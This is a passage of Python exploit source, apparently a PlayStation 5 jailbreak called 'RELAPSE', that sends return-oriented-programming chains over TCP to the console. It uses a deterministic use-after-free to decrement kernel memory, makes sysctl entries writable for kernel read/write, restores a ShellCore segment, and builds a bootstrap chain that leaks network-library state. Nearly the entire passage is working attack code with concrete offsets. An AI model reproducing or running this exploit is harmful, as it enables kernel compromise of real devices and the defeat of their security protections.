            eboot_segs + dl['seg_size'], orig_seg_size)
        repair_args_len = (len(repair_args) + 0xF) & ~0xF
        chain = self.stage_recv_into(ARGS_ADDR, repair_args_len)
        self._send_chain(chain)
        time.sleep(0.002)
        conn.sendall(repair_args.ljust(repair_args_len, b'\x00'))
        _recv_exact(conn, 4)

        print('[*] Restoring ShellCore segment via crossed pipes...')
        # stage_call_shellcode aligns the C stack to RSP % 16 == 8.
        chain = self.stage_call_shellcode(
            sc_base + POST_RETURN_REPAIR_OFFSET, ARGS_ADDR,
            result_offset=0x40, result_size=0x18,
            stack_top=sc_stack_top)
        self._send_chain(chain)
        repair_result = _recv_exact(conn, 0x18, timeout=30)
        if len(repair_result) != 0x18:
            raise TimeoutError('post-return segment repair did not respond')
        repair_status, repair_step, after_addr, after_size = struct.unpack(
            '<iIQQ', repair_result)
        print(f'  repair status={repair_status} step={repair_step} '
              f'addr=0x{after_addr:x} size=0x{after_size:x}')
        if repair_status != 0 or after_addr != orig_seg_addr or \
                after_size != orig_seg_size:
            self._send_chain(self.stage_done('SHELLCORE SEGMENT RESTORE FAILED',
                                             halt=True))
            return False

        self._send_chain(self.stage_done(f'JAILBREAK OK kbase=0x{self.kbase:x}', halt=False))
        ack = _recv_exact(conn, 4, timeout=10)
        if ack == b'DONE':
            print(f'  [+] PS5 acknowledged thread exit')
        conn.close()
        print(f'\n{"="*64}')
        print(f'  RELAPSE: DONE — DHCPv6 thread exited, TCP closed')
        print(f'  elfldr payload server should be on port 9021')
        print(f'{"="*64}')
        return True

    # ── Diagnostics ──

    def _run_diag(self):
        tests = ['ping', 'socketpair', 'aio_submit', 'aio_poll', 'setup_mini']
        for test in tests:
            chain = self.stage_diag(test)
            print(f'  {test}: ', end='', flush=True)
            self._send_chain(chain)
            data = _recv_exact(self.conn, 8, timeout=15)
            if len(data) < 8:
                print(f'FAIL')
                self._send_chain(self.stage_done(f'DIAG FAIL: {test}', halt=True))
                return False
            print(f'OK  0x{_u32(data,0):08x} 0x{_u32(data,4):08x}')
        self._send_chain(self.stage_done('DIAG ALL OK', halt=True))
        return True

    # ── Wobkot-style deterministic UAF ──

    def _make_karw_wobkot(self):
        """Wobkot-style deterministic UAF → arbitrary decrement → sysctl R/W.
        Returns True if sysctl R/W primitives are established.
        """
        conn = self.conn
        ro = self.ro

        # OID A = kern.smp.cpus, OID B = kern.smp.maxcpus
        cpus_oid = self.kbase + ro['oid_a']['kind'] - 0x1C
        maxcpus_oid = self.kbase + ro['oid_b']['kind'] - 0x1C

        targets = [
            cpus_oid + 0x21,       # decrement arg1 BYTE1 → points to maxcpus arg1
            cpus_oid + 0x1F,       # decrement kind BYTE3 → 0x80→0x7F (writable)
            maxcpus_oid + 0x58,    # decrement oid_enabled → allow userland
            maxcpus_oid + 0x1F,    # decrement kind BYTE3 → 0x80→0x7F (writable)
        ]

        mutex_kaddr = self.kbase + ro['node_mutex']
        num_reqs = len(targets) + 2  # first+last excluded from cancel

        print(f'\n[*] Wobkot-style UAF (deterministic, no race)')
        print(f'    cpus_oid=0x{cpus_oid:x}  maxcpus_oid=0x{maxcpus_oid:x}')
        print(f'    mutex=0x{mutex_kaddr:x}  num_reqs={num_reqs}')

        # Step 1: Submit multi request
        chain = self.stage_wobkot_submit(num_reqs)
        self._send_chain(chain)
        ids_data = _recv_exact(conn, num_reqs * 4)
        all_ids = [_u32(ids_data, i * 4) for i in range(num_reqs)]
        print(f'[+] Submitted: ids={[hex(x) for x in all_ids]}')

        # Step 2: Poll to confirm all pending
        chain = self.stage_wobkot_poll(ids_data, num_reqs)
        self._send_chain(chain)
        states_data = _recv_exact(conn, num_reqs * 4)
        states = [_u32(states_data, i * 4) & 0xFFFF for i in range(num_reqs)]
        print(f'    states after submit: {states}')

        # Step 3+4 combined: Wait (UAF) + all sprays in ONE chain (no round-trips)
        chain = self.stage_wobkot_uaf_all(
            ids_data, num_reqs, targets, mutex_kaddr, num_reqs)
        self._send_chain(chain)
        result_data = _recv_exact(conn, 4 + len(targets) * 4)
        wait_rv = struct.unpack_from('<i', result_data, 0)[0]
        print(f'    wait rv={wait_rv} (expected: timeout)')
        for ti, target in enumerate(targets):
            cancel_rv = struct.unpack_from('<i', result_data, 4 + ti * 4)[0]
            print(f'    decrement #{ti}: 0x{target:x} → rv={cancel_rv}')

        # Step 5: Verify — try writing to kern.smp.cpus
        chain = self.stage_write_test('kern.smp.cpus', 0x41414141)
        self._send_chain(chain)
        data = _recv_exact(conn, 12)
        orig = _u32(data, 0)
        readback = _u32(data, 4)
        print(f'    verify: orig=0x{orig:x} readback=0x{readback:x}')

        if readback == 0x41414141:
            print(f'[+] kern.smp.cpus IS WRITABLE!')
            # Restore original value
            chain = self.stage_write_test('kern.smp.cpus', orig)
            self._send_chain(chain)
            _recv_exact(conn, 12)
            self._wobkot_uaf_ids = all_ids
            return True
        else:
            print(f'[-] kern.smp.cpus not writable (val=0x{readback:x})')
            return False




def bootstrap_dump_regions(N, fw, buf_data_off=None):
    """Post-GOT-leak libSceNet state to stream over TCP for diagnostics."""
    sn = fw.sn
    bdo = buf_data_off if buf_data_off is not None else sn['buf_recv']
    return [
        ('conn_fd_pool', N + bdo + 0x1000, 0x10),
        ('conn_fd_safe', N + N_OFF_CONN_FD,            0x10),
        ('buf_hdr',      N + sn['buf_hdr'],            0x40),
        ('data_start',   N + sn['data_start'],         0x20),
        ('timer_mgr',    N + sn['timer_mgr'],          0x40),
        ('session_head', N + sn['session_head'],        0x40),
    ]


def build_chain_relapse(N, LC, LK_base, base, kernel_base, ko,
                        fw=None, diag=False, buf_data_off=None):
    """Bootstrap chain: echo test + reload_loop into CHAIN_B."""
    r = Rop(N, LC, LK_base, base, fw=fw)
    sn = r.fw.sn
    buf_off = buf_data_off if buf_data_off is not None else sn['buf_recv']
    BUF = N + buf_off
    CHAIN_B = N + buf_off + 0x41E90
    RELOAD_SIZE = _RELOAD_SIZE
    CONN_FD_LOC = N + N_OFF_CONN_FD
    POOL_FD_LOC = BUF + 0x1000
    r.conn_fd_loc = CONN_FD_LOC

    mp_slot = r.pos() + 8
    r.pop_rdi(0); r.pop_rsi(0); r.call_lk('pipe2')
    r.repair_net_state()

    # Copy the accepted TCP fd from the pool location (where stage3
    # stored it) to a safe slot outside libSceNet's allocator pool,
    # so DHCPv6 receive processing cannot clobber it.
    r.align()
    r.set_args(CONN_FD_LOC, POOL_FD_LOC, 8)
    r.call_n(sn['plt_memcpy'])

    if diag:
        r.notif_tcp_later(b'B:ALIVE!')

    r.nop()
    m0 = r.pos() + 8
    r.pop_rdi(0); r.call_n(sn['sendnotif'])

    buf_slot = r.tcp_send(8)

    if diag:
        for name, addr, size in bootstrap_dump_regions(N, fw=fw, buf_data_off=buf_off):
            r.tcp_send_addr(addr, size)

    r.reload_loop(CHAIN_B, size=RELOAD_SIZE, conn_fd_loc=CONN_FD_LOC)

    echo = r.place(struct.pack('<II', 0xDEADBEEF, 0xCAFEF00D))
    r.place(b'\x00' * 1400)
    mp = r.place(b'\x00' * 8)
    s0 = r.place(b'RELAPSE BOOT\x00')

    r.set(mp_slot, r.addr(mp))
    r.set(m0, r.addr(s0))
    r.set(buf_slot, r.addr(echo))
    return r.build(auto_ending=False)
